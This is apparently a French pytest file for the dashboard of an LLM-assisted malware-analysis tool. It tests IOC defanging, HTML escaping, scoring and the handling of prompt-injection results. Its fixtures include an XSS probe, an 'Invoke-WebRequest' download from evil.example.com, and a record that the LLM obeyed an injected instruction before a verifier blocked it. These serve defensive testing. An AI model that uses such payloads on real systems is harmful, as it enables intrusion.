"""Tableau de bord (malsight tableau) : neutralisation, échappement, chiffres jamais additionnés."""
import json
from pathlib import Path

import pytest

from malsight.tableau import donnees, generer
from malsight.tableau.donnees import charger_injection, charger_serie, fil_de_preuve, neutraliser
from malsight.tableau.generer import code_en_ligne, constatations, exemple_de_preuve, nombre, pourcent

PIEGE = '<script>alert(1)</script>'


def test_neutraliser_url_ip_domaine():
    assert neutraliser("http://update.malsight.lab/outil.txt") == "hxxp://update[.]malsight[.]lab/outil.txt"
    assert neutraliser("HTTPS://a.b.c:8080/x") == "hxxps://a[.]b[.]c:8080/x"
    assert neutraliser("ping 10.0.0.1") == "ping 10[.]0[.]0[.]1"
    assert neutraliser('domaine "c2.malsight.lab"') == 'domaine "c2[.]malsight[.]lab"'
    assert neutraliser("foo.bar", "domain") == "foo[.]bar"


def test_neutraliser_laisse_les_fichiers():
    assert neutraliser(r"C:\Temp\outil.exe") == r"C:\Temp\outil.exe"
    assert neutraliser("archive.zip") == "archive.zip"
    assert neutraliser("") == ""


def test_code_en_ligne_echappe():
    sortie = str(code_en_ligne(f"lance `{PIEGE}` puis {PIEGE}"))
    assert "<script>" not in sortie
    assert "<code>&lt;script&gt;" in sortie
    assert str(code_en_ligne("un ` orphelin")) == "un ` orphelin"


def test_fil_de_preuve():
    f = fil_de_preuve(r"règle R-T1053.005-registre : HKLM\X\MalsightTest (svchost.exe (1448))")
    assert f == {"regle": "R-T1053.005-registre", "valeur": r"HKLM\X\MalsightTest", "processus": "svchost.exe (1448)"}
    assert fil_de_preuve("chaîne libre du LLM") is None


def test_nombre_et_pourcent():
    assert nombre(0.786) == "0,786"
    assert nombre(None) == "—"
    assert nombre(10) == "10"
    assert pourcent(0.8333) == "83 %"
    assert pourcent(None) == "—"


def _rapport(tid: str, evidence: str) -> dict:
    return {"sample": {"filename": f"{tid}.ps1", "sha256": "a" * 64, "md5": "b" * 32, "size": 1},
            "executive_summary": f"Résumé {PIEGE} vers http://evil.example.com/x",
            "attack": [{"id": "T1053.005", "name": "Scheduled Task", "source": "rule", "confidence": "high", "evidence": evidence}],
            "iocs": [{"type": "domain", "value": "evil.example.com", "source": "extraction"},
                     {"type": "url", "value": "http://evil.example.com/x", "source": "extraction"}],
            "sensitive_apis": [{"name": "Invoke-WebRequest", "category": "reseau", "source": "static_string",
                                "evidence": f"code : Invoke-WebRequest -Uri http://evil.example.com/x {PIEGE}"}],
            "rejected_claims": [PIEGE]}


def _serie(dossier: Path, mode: str, ids: list[str], vraies: int) -> None:
    bilan = {}
    for i, tid in enumerate(ids):
        (dossier / tid).mkdir(parents=True)
        (dossier / tid / "report.json").write_text(json.dumps(_rapport(
            tid, rf"règle R-T1053.005-fichier : C:\Tasks\{PIEGE} (svchost.exe (1))")), encoding="utf-8")
        ok = i < vraies
        bilan[tid] = {"json_valide": True, "temps_s": 1.0, "attack_attendues": ["T1053.005"],
                      "attack_vraies": ["T1053.005"] if ok else [], "attack_en_trop": [],
                      "attack_ratees": [] if ok else ["T1053.005"], "attack_vraies_tol": ["T1053.005"] if ok else [],
                      "attack_en_trop_tol": [], "iocs_trouves": 2, "iocs_attendus": 2,
                      "suggestions": [], "suggestions_vraies": []}
    (dossier / "bilan.json").write_text(json.dumps(bilan), encoding="utf-8")


@pytest.fixture
def depot(tmp_path):
    _serie(tmp_path / "docs/resultats/dev_v2_regles", "regles", ["T01", "T02", "T03"], 2)
    _serie(tmp_path / "docs/resultats/mesure_finale/labo_v2_regles", "regles", ["T13", "T14"], 1)
    inj = tmp_path / "docs/resultats/injection_gemma4_e4b"
    inj.mkdir(parents=True)
    (inj / "criteres.md").write_text(
        "| Variante | Classement | Garde d'extraction | IOC conservés |\n| --- | --- | --- | --- |\n"
        "| chaines | **le LLM a résisté** | — | oui |\n"
        "| faux | **le LLM a obéi mais le vérificateur a bloqué** | domain=evil.example.com | oui |\n", encoding="utf-8")
    return tmp_path


def test_charger_injection(depot):
    v = charger_injection(depot / "docs/resultats/injection_gemma4_e4b")
    assert [x.nom for x in v] == ["chaines", "faux"]
    assert (v[1].criteres_ok, v[1].criteres, v[1].extraction) == (1, 1, "domain=evil.example.com")


def test_constatations_ne_melangent_pas_dev_et_validation(depot):
    s = {"dev-regles": charger_serie("dev-regles", "developpement", "regles", depot / "docs/resultats/dev_v2_regles"),
         "val-regles": charger_serie("val-regles", "validation", "regles", depot / "docs/resultats/mesure_finale/labo_v2_regles")}
    cs = constatations(s, [], None)
    assert [c.valeur for c in cs[:2]] == ["2/3", "1/2"]
    ioc = next(c for c in cs if "indicateurs" in c.texte)
    assert ioc.valeur == "6/6"                      # développement seul, jamais 10/10
    assert exemple_de_preuve(s["dev-regles"])[0][0] == "Exemple"


def test_generer_echappe_et_neutralise(depot):
    pages = generer.generer(depot, depot / "site", avec_dataset=False)
    noms = {p.relative_to(depot / "site").as_posix() for p in pages}
    assert {"index.html", "evaluation.html", "cas/index.html", "cas/dev-regles/T01.html",
            "dataset.html", "injection.html"} <= noms
    assert (depot / "site/static/style.css").exists()
    for p in pages:
        html = p.read_text(encoding="utf-8")
        assert "<script>alert" not in html, p
        assert "http://evil" not in html and 'href="http' not in html, p
    cas = (depot / "site/cas/dev-regles/T01.html").read_text(encoding="utf-8")
    assert "evil[.]example[.]com" in cas and "hxxp://" in cas
    assert "Content-Security-Policy" in cas
    assert 'id="apis"' in cas and "<code>Invoke-WebRequest</code>" in cas and "static_string" in cas


def test_dataset_ne_lit_jamais_la_validation(tmp_path, monkeypatch):
    man = tmp_path / "m.json"
    man.write_text(json.dumps({"source": "s", "licence": "Apache-2.0", "journaux": [
        {"chemin": "a", "partie": "developpement", "technique_couverte": True},
        {"chemin": "b", "partie": "validation", "technique_couverte": True}]}), encoding="utf-8")
    parties = []

    def faux_evaluer(manifeste, dossier, partie, autoriser_validation=False):
        parties.append((partie, autoriser_validation))
        return []

    import malsight.evaluation.dataset as ev
    monkeypatch.setattr(ev, "evaluer", faux_evaluer)
    ds = donnees.charger_dataset(man, tmp_path, evaluer_dev=True)
    assert parties == [("developpement", False)]
    assert ds.par_partie == {"developpement": 1, "validation": 1}


def test_validation_dataset_lue_dans_la_mesure_finale_jamais_evaluee(tmp_path, monkeypatch):
    man = tmp_path / "m.json"
    man.write_text(json.dumps({"source": "s", "licence": "Apache-2.0", "journaux": [
        {"chemin": "b", "partie": "validation", "technique_couverte": True}]}), encoding="utf-8")
    figee = tmp_path / "splunk_validation.json"
    resume = {"journaux": 1, "etats": {"ok": 1}, "vp": 1, "fp": 2, "fn": 0, "precision": 0.333,
              "rappel": 1.0, "f1": 0.5, "par_technique": {}}
    figee.write_text(json.dumps({"partie": "validation", "resume": resume, "journaux": []}), encoding="utf-8")

    def interdit(*a, **k):
        raise AssertionError("la validation ne doit jamais être réévaluée par le tableau")

    import malsight.evaluation.dataset as ev
    monkeypatch.setattr(ev, "evaluer", interdit)
    ds = donnees.charger_dataset(man, None, evaluer_dev=False, validation=figee)
    assert ds.resume_val == resume
    c = [x for x in constatations({}, [], ds) if "Mesure finale" in x.texte]
    assert len(c) == 1 and "1 des 1 techniques" in c[0].texte and "2 détections" in c[0].texte
    assert donnees.charger_dataset(man, None, evaluer_dev=False, validation=tmp_path / "absente.json").resume_val is None
